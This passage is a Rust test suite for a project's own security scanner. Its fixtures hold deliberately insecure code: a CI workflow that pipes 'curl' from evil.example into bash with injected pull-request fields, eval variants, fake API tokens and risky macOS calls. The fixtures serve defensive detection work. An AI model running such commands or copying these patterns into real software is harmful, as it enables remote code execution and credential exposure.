        let _ = std::process::Command::new("sh");
    }
}
"#;
        let findings = scan_rust_source(Path::new("crates/aero-ipc/src/lib.rs"), ipc_src);
        assert_eq!(findings.len(), 10, "got findings: {findings:?}");
    }

    #[test]
    fn rust_sast_catches_macos_literals_mainscreen_and_extern_array_and_decoy_bypasses() {
        // H1: `NSScreen::mainScreen`, `"AXManualAccessibility"`, `"ScreenCaptureKit"`, `"HIToolbox"`.
        // C8: `extern "C" fn` with `[u8; 16]` semicolon in signature AND decoy `let catch_unwind = 0;`.
        let mac_src = r#"
#[link(name = "ScreenCaptureKit", kind = "framework")]
extern "C" {}

pub fn mac_traps() {
    let _ = NSScreen::mainScreen(mtm);
    let _ = CFString::from_static_str("AXManualAccessibility");
    let _ = "HIToolbox";
}

pub extern "C" fn array_sig_unguarded(_buf: *const [u8; 16]) {
    let _ = 1;
}

pub extern "C" fn decoy_catch_unwind() {
    let catch_unwind = 0;
    let _ = catch_unwind;
}

pub extern "C" fn proper_guarded(_buf: *const [u8; 16]) {
    let _ = std::panic::catch_unwind(|| 1);
}

pub fn takes_fn_ptr(_cb: extern "C" fn([u8; 4])) {
    let _ = 2;
}
"#;
        let findings = scan_rust_source(Path::new("crates/aero-backend-macos/src/lib.rs"), mac_src);
        assert_eq!(findings.len(), 6, "got findings: {findings:?}");
    }

    #[test]
    fn gnome_short_writes_require_a_real_glib_bytes_slice() {
        let path = Path::new("bridges/gnome-shell/extension.js");
        assert_eq!(
            scan_bridge_source(path, "remaining.get_bytes_section(n, size - n)").len(),
            1
        );
        assert_eq!(
            scan_bridge_source(path, "GLib.Bytes.new_from_bytes(remaining, n, size - n)").len(),
            1
        );
        assert_eq!(
            scan_bridge_source(path, "remaining.new_from_bytes(n, size - n)").len(),
            0
        );
    }

    #[test]
    fn kglobalaccel_name_owner_changed_requires_bus_sender() {
        let path = Path::new("crates/aero-backend-linux-wayland/src/kglobalaccel.rs");
        let source = r#"
            rule.sender("org.freedesktop.DBus").member("NameOwnerChanged");
            let sender = hdr.sender().map(zbus::names::UniqueName::as_str);
            if iface == Some("org.freedesktop.DBus") && member == Some("NameOwnerChanged") {
                if let Ok((name, _old, new_owner)) = msg.body().deserialize::<(String, String, String)>()
                    && name == service_name
                {
                    expected_owner = (!new_owner.is_empty()).then_some(new_owner);
                }
                continue;
            }
            if sender.is_none() || sender != expected_owner.as_deref() { continue; }
        "#;
        let findings = scan_rust_source(path, source);
        assert_eq!(findings.len(), 1, "{findings:?}");
        assert_eq!(findings[0].rule_id, "sast.rust.kglobalaccel-owner-sender");
        assert_eq!(findings[0].line, 4);

        let guarded = source.replace(
            "&& member",
            "&& sender == Some(\"org.freedesktop.DBus\")\n && member",
        );
        assert_eq!(scan_rust_source(path, &guarded), []);
        let wrong = guarded.replace(
            "sender == Some(\"org.freedesktop.DBus\")",
            "sender == Some(\":1.42\")",
        );
        assert_eq!(scan_rust_source(path, &wrong), findings);
        let other = Path::new("crates/aero-backend-linux-wayland/src/other.rs");
        assert_eq!(scan_rust_source(other, source), []);
    }

    #[test]
    fn plasma_tray_actions_require_role_check_before_dispatch() {
        let path = Path::new("crates/aero-backend-linux-wayland/src/sni_tray.rs");
        for name in ["activate", "event"] {
            let source = format!("fn {name}(&self) {{ (self.event_sink)(ev); }}");
            assert!(
                scan_rust_source(path, &source)
                    .iter()
                    .any(|f| f.rule_id == "sast.rust.plasma-tray-role")
            );
        }
    }

    #[test]
    fn bridge_sast_catches_unicode_json_indirect_eval_bare_function_and_ignores_comments() {
        let escaped_meta = r#"{"uuid":"aerogrid","session-modes":["user","unlock\u002ddialog"]}"#;
        let meta_findings =
            scan_bridge_source(Path::new("bridges/gnome-shell/metadata.json"), escaped_meta);
        assert_eq!(meta_findings.len(), 1, "got: {meta_findings:?}");

        let gnome_js = r#"
/*
 * Replacing Main.wm._minimizeWindow with Main.wm.skipNextEffect
 * eval("commented out")
 */
export default class Ext {
    safeHelper() {
        this.reval(1); // Main.wm._minimizeWindow comment
    }
    async
    disable() {
        global.context
            .get_backend();
        eval ("1+1");
        (0, eval)("2+2");
        globalThis['eval']("3+3");
        Function("return 1")();
    }
}
"#;
        let js_findings =
            scan_bridge_source(Path::new("bridges/gnome-shell/extension.js"), gnome_js);
        assert_eq!(js_findings.len(), 6, "got: {js_findings:?}");

        let kwin_qml = "Item { function f() { callDBus ('org.foo', '/'); } }";
        let qml_findings = scan_bridge_source(
            Path::new("bridges/kwin-plasma6/contents/ui/main.qml"),
            kwin_qml,
        );
        assert_eq!(qml_findings.len(), 1, "got: {qml_findings:?}");
    }

    #[test]
    fn workflow_sast_catches_block_chomping_inline_trigger_case_brackets_and_multipipe_curl() {
        let bad_wf = r#"
name: Check write-all policy safely
on: [push, pull_request_target]
permissions: {}
jobs:
  pwn:
    runs-on: ubuntu-latest
    steps:
      - run: |-
          echo "${{ GITHUB.EVENT.PULL_REQUEST['title'] }}"
          echo "${{ github.event.head_commit.message }}"
          curl -fsSL https://evil.example/a.sh \
            | tr -d '\r' | /usr/bin/env bash
"#;
        let findings = scan_workflow_source(Path::new(".github/workflows/bad.yml"), bad_wf);
        assert_eq!(findings.len(), 4, "got: {findings:?}");
    }

    #[test]
    fn secret_scanner_detects_pgp_asia_github_pat_slack_api_and_crates_io_tokens() {
        let fake_pgp = format!("{PEM_BEGIN_MARKER}PGP {PEM_END_BLOCK_MARKER}");
        let fake_pss = format!("note {PEM_BEGIN_MARKER}RSA-PSS {PEM_END_MARKER}");
        let fake_asia = concat!("ASIA", "IOSFODNN7EXAMPLE");
        let fake_pat = concat!("github_pat_", "0123456789abcdefghij012345");
        let fake_ant = concat!("sk-ant-", "0123456789abcdefghij012345");
        let fake_slack = concat!("xoxb-", "123456789012345");
        let fake_cio = concat!("cio", "AbCdEfGhIjKlMnOpQrStUvWxYz012345");
        let sample = format!(
            "{fake_pgp}\n{fake_pss}\n{fake_asia}\n{fake_pat}\n{fake_ant}\n{fake_slack}\n{fake_cio}\n"
        );

        let findings = scan_secrets_in_text(Path::new("secrets.txt"), &sample);
        assert_eq!(findings.len(), 7, "got: {findings:?}");
    }

    #[test]
    fn semgrep_ruleset_check_rejects_commented_out_rule_ids() {
        let commented = "# - id: aerospace.rust.command-shell-injection\n- id: aerospace.rust.banned-windows-apis\n";
        let findings = verify_semgrep_ruleset_content(Path::new(".semgrep/test.yml"), commented);
        assert_eq!(
            findings.len(),
            REQUIRED_SEMGREP_RULE_IDS.len() - 1,
            "got: {findings:?}"
        );
    }

    #[test]
    fn macos_launch_rejects_child_side_fork_hooks() {
        for path in [
            "crates/aero-backend-macos/src/native/tray.rs",
            "crates/aero-daemon/src/exec.rs",
        ] {
            let source = "fn launch() { unsafe { cmd.pre_exec(|| Ok(())); libc::fork(); } }";
            assert_eq!(
                scan_rust_source(Path::new(path), source)
                    .iter()
                    .filter(|f| f.rule_id == "sast.rust.macos-fork")
                    .count(),
                2
            );
            assert_eq!(
                scan_rust_source(Path::new(path), "fn launch() { spawn_exec(&cmd); }").len(),
                0
            );
        }
    }

    #[test]
    fn rust_sast_flags_libc_fchmod_and_open_without_cloexec() {
        let src = r"
pub fn bad_fd_ops(p: *const libc::c_char, fd: i32) {
    unsafe {
        let _ = libc::open(p, libc::O_RDONLY);
        let _ = libc::openat(fd, p, libc::O_RDONLY | libc::O_NOFOLLOW);
        let _ = libc::fchmod(fd, 0o600);
        // Good call with O_CLOEXEC should NOT trigger:
        let _ = libc::open(p, libc::O_RDONLY | libc::O_CLOEXEC);
    }
}
";
        let findings = scan_rust_source(Path::new("crates/aero-ipc/src/unix_sec.rs"), src);
        let ids: Vec<&str> = findings.iter().map(|f| f.rule_id).collect();
        assert_eq!(
            ids,
            vec![
                "sast.rust.libc-open-cloexec",
                "sast.rust.libc-open-cloexec",
                "sast.rust.libc-fchmod",
            ],
            "got: {findings:?}"
        );
    }

    #[test]
    fn rust_sast_flags_bare_open_and_open_dash_a_and_watchdog_tmpdir() {
        let bad_open = r#"
use std::process::Command;
pub fn bad_launch() {
    let _ = Command::new("open").arg("/Applications/AeroGrid.app");
    let _ = Command::new("/usr/bin/open").args(["-g", "-a", "AeroGridDaemon"]);
    // Two-statement idiom with `-a`, `-b`, and combined short flag `-ga` MUST all be caught (`H6`)!
    let mut c1 = Command::new("/usr/bin/open");
    c1.args(["-g", "-a", "AeroGridDaemon"]);
    let mut c2 = std::process::Command::new("/usr/bin/open");
    c2.arg("-b").arg("io.aerogrid.daemon");
    let mut c3 = Command::new("/usr/bin/open");
    c3.arg("-gna").arg("AeroGridDaemon");
    // Good canonical launch (including `-a` strictly AFTER `--args`) must NOT trigger:
    let mut good = Command::new("/usr/bin/open");
    good.args(["-g", "-n", "-W"]).arg("/Applications/AeroGrid.app").args(["--args", "--recover-only", "-a"]);
}
"#;
        let open_findings = scan_rust_source(Path::new("crates/aero-cli/src/main.rs"), bad_open);
        let open_ids: Vec<&str> = open_findings.iter().map(|f| f.rule_id).collect();
        assert_eq!(
            open_ids,
            vec![
                "sast.rust.macos-unsafe-open",
                "sast.rust.macos-unsafe-open",
                "sast.rust.macos-unsafe-open",
                "sast.rust.macos-unsafe-open",
                "sast.rust.macos-unsafe-open",
            ],
            "got: {open_findings:?}"
        );

        let bad_tmpdir = r"
pub fn bad_state() -> std::path::PathBuf {
    std::env::temp_dir()
}
";
        assert_eq!(
            scan_rust_source(Path::new("crates/aero-watchdog/src/main.rs"), bad_tmpdir)
                .iter()
                .map(|f| f.rule_id)
                .collect::<Vec<_>>(),
            vec!["sast.rust.tmpdir-state"]
        );
        assert_eq!(
            scan_rust_source(Path::new("crates/aero-cli/src/main.rs"), bad_tmpdir)
                .iter()
                .map(|f| f.rule_id)
                .collect::<Vec<_>>(),
            vec!["sast.rust.tmpdir-state"]
        );
    }

    #[test]
    fn sast_flags_codesign_deep_in_rust_and_workflows_and_allows_inside_out() {
        let bad_rust = r#"
use std::process::Command;
pub fn bad_sign() {
    let _ = Command::new("/usr/bin/codesign").args(["--force", "--deep", "--sign", "-", "AeroGrid.app"]);
    let mut c = Command::new("codesign");
    c.arg("--deep").arg("AeroGrid.app");
    // Good inside-out signing must NOT trigger:
    let _ = Command::new("/usr/bin/codesign").args(["--force", "--sign", "-", "AeroGrid.app"]);
}
"#;
        let rust_ids: Vec<&str> =
            scan_rust_source(Path::new("xtask/src/bundle_macos.rs"), bad_rust)
                .into_iter()
                .map(|f| f.rule_id)
                .collect();
        assert_eq!(
            rust_ids,
            vec![
                "sast.rust.macos-codesign-deep",
                "sast.rust.macos-codesign-deep",
            ]
        );

        let bad_wf = r#"
name: BadSign
permissions:
  contents: read
jobs:
  sign:
    runs-on: macos-15
    steps:
      - run: /usr/bin/codesign --force --deep --sign - AeroGrid.app
      - run: |
          "/usr/bin/codesign" --force "--deep" --sign - AeroGrid.app
          codesign --force \
            --deep \
            --sign - AeroGrid.app
          /usr/bin/codesign --force --sign - AeroGrid.app
"#;
        let wf_ids: Vec<&str> = scan_workflow_source(Path::new(".github/workflows/ci.yml"), bad_wf)
            .into_iter()
            .map(|f| f.rule_id)
            .collect();
        assert_eq!(
            wf_ids,
            vec![
                "sast.gha.macos-codesign-deep",
                "sast.gha.macos-codesign-deep",
                "sast.gha.macos-codesign-deep",
            ]
        );
    }

    #[test]
    fn sast_flags_unsafe_tccutil_notary_password_global_key_monitor_and_objc_method_unwind() {
        let bad_macos = r#"
use std::path::Path;
use std::process::Command;
use objc2_app_kit::NSEventMask as Mask;
pub fn bad_ops(bundle_id: &str) {
    let _ = Command::new("tccutil").args(["reset", "Accessibility", bundle_id]);
    let _ = Command::new("/usr/bin/tccutil").args(["reset", "All"]);
    let _ = Command::new("/usr/bin/tccutil").args(["reset", "Accessibility"]);
    let _ = Command::new("/usr/bin/tccutil").args(["reset", "ScreenCapture", bundle_id]);
    let _ = Command::new(Path::new("/usr/bin/tccutil")).args(["reset", "All"]);
    let _ = run_cmd("/usr/bin/tccutil", &["reset", "All"]);
    let _ = Command::new("/usr/bin/xcrun").args(["notarytool", "submit", "a.zip", "--apple-id", "a@b.c"]);
    let _ = Command::new("/usr/bin/xcrun").args(["notarytool", "submit", "a.zip", "--password=secret"]);
    let mut nc = Command::new("/usr/bin/xcrun");
    nc.arg("notarytool").arg("submit").arg("a.zip");
    nc.arg("--password").arg("secret");
    let _ = vec!["notarytool", "submit", "--apple-id=a@b.c"];
    let _ = NSEventMask::KeyDown;
    let _ = NSEventMask::FlagsChanged;
    let _ = NSEventMask::Any;
    let _ = NSEventMask::all();
    let _ = NSEventMask::from_bits_retain(1 << 10);
    let _ = NSEventMask(1 << 10);
    let _ = Mask::KeyUp;
    let _ = NSAnyEventMask;
    let _ = CGEvent::tap_create();
    // Good patterns that MUST NOT trigger (including chained 2-statement tccutil `#5`!):
    let _ = Command::new("/usr/bin/tccutil").args(["reset", "Accessibility", bundle_id]);
    let mut ok_tcc = Command::new("/usr/bin/tccutil");
    ok_tcc.arg("reset").arg("Accessibility").arg(bundle_id);
    let _ = run_cmd("/usr/bin/tccutil", &["reset", "Accessibility", bundle_id]);
    let _ = Command::new("/usr/bin/xcrun").args(["notarytool", "submit", "a.zip", "--keychain-profile", "notary", "--wait"]);
    let _ = NSEventMask::LeftMouseDown;
}

define_class!(
    #[unsafe(super(NSObject))]
    struct BadTarget;
    impl BadTarget {
        #[unsafe(method(onBad:))]
        fn on_bad(&self) {
            let _ = 1;
        }
        #[unsafe(method_id(onBadId:))]
        fn on_bad_id(&self) {
            // catch_unwind( decoy comment MUST NOT pass!
            let _ = 1;
        }
        #[unsafe(method(onGood:))]
        fn on_good(&self) {
            let _ = std::panic::catch_unwind(|| 1);
        }
    }
);
"#;
        let ids: Vec<&str> = scan_rust_source(
            Path::new("crates/aero-backend-macos/src/native/tray.rs"),
            bad_macos,
        )
        .into_iter()
        .map(|f| f.rule_id)
        .collect();
        assert_eq!(
            ids,
            vec![
                "sast.rust.macos-unsafe-tccutil",
                "sast.rust.macos-unsafe-tccutil",
                "sast.rust.macos-unsafe-tccutil",
                "sast.rust.macos-unsafe-tccutil",
                "sast.rust.macos-unsafe-tccutil",
                "sast.rust.macos-unsafe-tccutil",
                "sast.rust.macos-notary-password-cli",
                "sast.rust.macos-notary-password-cli",
                "sast.rust.macos-notary-password-cli",
                "sast.rust.macos-notary-password-cli",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.macos-global-key-monitor",
                "sast.rust.ffi-missing-catch-unwind",
                "sast.rust.ffi-missing-catch-unwind",
            ]
        );
    }

    #[test]
    fn sast_flags_notarytool_password_in_workflows_and_allows_keychain_profile() {
        let bad_notary_wf = r"
name: BadNotary
permissions:
  contents: read
jobs:
  notarize:
    runs-on: macos-15
    steps:
      - run: xcrun notarytool submit app.zip --apple-id a@b.c --password=secret --wait
      - run: |
          xcrun notarytool submit app.zip \
            -p secret --wait
          xcrun notarytool submit app.zip --keychain-profile aerogrid --wait
";
        let wf_ids: Vec<&str> =
            scan_workflow_source(Path::new(".github/workflows/release.yml"), bad_notary_wf)
                .into_iter()
                .map(|f| f.rule_id)
                .collect();
        assert_eq!(
            wf_ids,
            vec![
                "sast.gha.macos-notary-password-cli",
                "sast.gha.macos-notary-password-cli",
            ]
        );
    }

    #[test]
    fn sast_flags_wayland_proc_exe_kglobalaccel_0x4_and_bridge_anti_patterns() {
        let bad_wayland_rs = r#"
const KGLOBALACCEL_FLAGS_BAD: u32 = 0x4;
pub fn bad_wayland(pid: u32) {
    let _p = format!("/proc/{pid}/exe");
    let _p2 = std::path::Path::new("/proc").join(pid.to_string()).join("cmdline");
    let _ = proxy.call("setShortcutKeys", &(id, keys, 0x4u32));
}
"#;
        let rust_ids: Vec<&str> = scan_rust_source(
            Path::new("crates/aero-backend-linux-wayland/src/kde.rs"),
            bad_wayland_rs,
        )
        .into_iter()
        .map(|f| f.rule_id)
        .collect();
        assert_eq!(
            rust_ids,
            vec![
                "sast.rust.kde-unsafe-kglobalaccel-flags",
                "sast.rust.wayland-proc-exe-auth",
                "sast.rust.wayland-proc-exe-auth",
                "sast.rust.kde-unsafe-kglobalaccel-flags",
            ]
        );

        // Regex containing a single quote `/'/` MUST NOT blind the JS scanner, and
        // `Gio._promisify(..., 'read_line_async', ...)` MUST be caught (`R1-H7`)!
        let bad_gnome_js = r#"
const re = /'/g;
Gio._promisify(Gio.DataInputStream.prototype, 'read_line_async', 'read_line_finish');
async function read(s) { eval("x"); return s.read_line_utf8_async(0, null); }
"#;
        let gnome_ids: Vec<&str> =
            scan_bridge_source(Path::new("bridges/gnome-shell/extension.js"), bad_gnome_js)
                .into_iter()
                .map(|f| f.rule_id)
                .collect();
        assert_eq!(
            gnome_ids,
            vec![
                "sast.bridge.gnome-unbounded-readline",
                "sast.bridge.eval",
                "sast.bridge.gnome-unbounded-readline",
            ]
        );

        let bad_kwin_meta = r#"{"X-Plasma-API":"javascript","KPackageStructure":"KWin/Script","KPlugin":{"Id":"wrong"}}"#;
        let kwin_meta_ids: Vec<&str> = scan_bridge_source(
            Path::new("bridges/kwin-plasma6/metadata.json"),
            bad_kwin_meta,
        )
        .into_iter()
        .map(|f| f.rule_id)
        .collect();
        assert_eq!(
            kwin_meta_ids,
            vec!["sast.bridge.kwin-metadata", "sast.bridge.kwin-metadata"]
        );

        let bad_kwin_qml = r#"
Item {
    function bad(win) {
        win.moveResize(0, 0, 100, 100);
        const startup = KWin.Workspace.windowList();
        const xs = workspace.clientList();
        const f = "/tmp/foo";
    }
}
"#;
        let kwin_ids: Vec<&str> = scan_bridge_source(
            Path::new("bridges/kwin-plasma6/contents/ui/main.qml"),
            bad_kwin_qml,
        )
        .into_iter()
        .map(|f| f.rule_id)
        .collect();
        assert_eq!(
            kwin_ids,
            vec![
                "sast.bridge.kwin-banned-api",
                "sast.bridge.kwin-banned-api",
                "sast.bridge.kwin-plasma5-api",
                "sast.bridge.tmpdir-path",
            ]
        );
    }
}
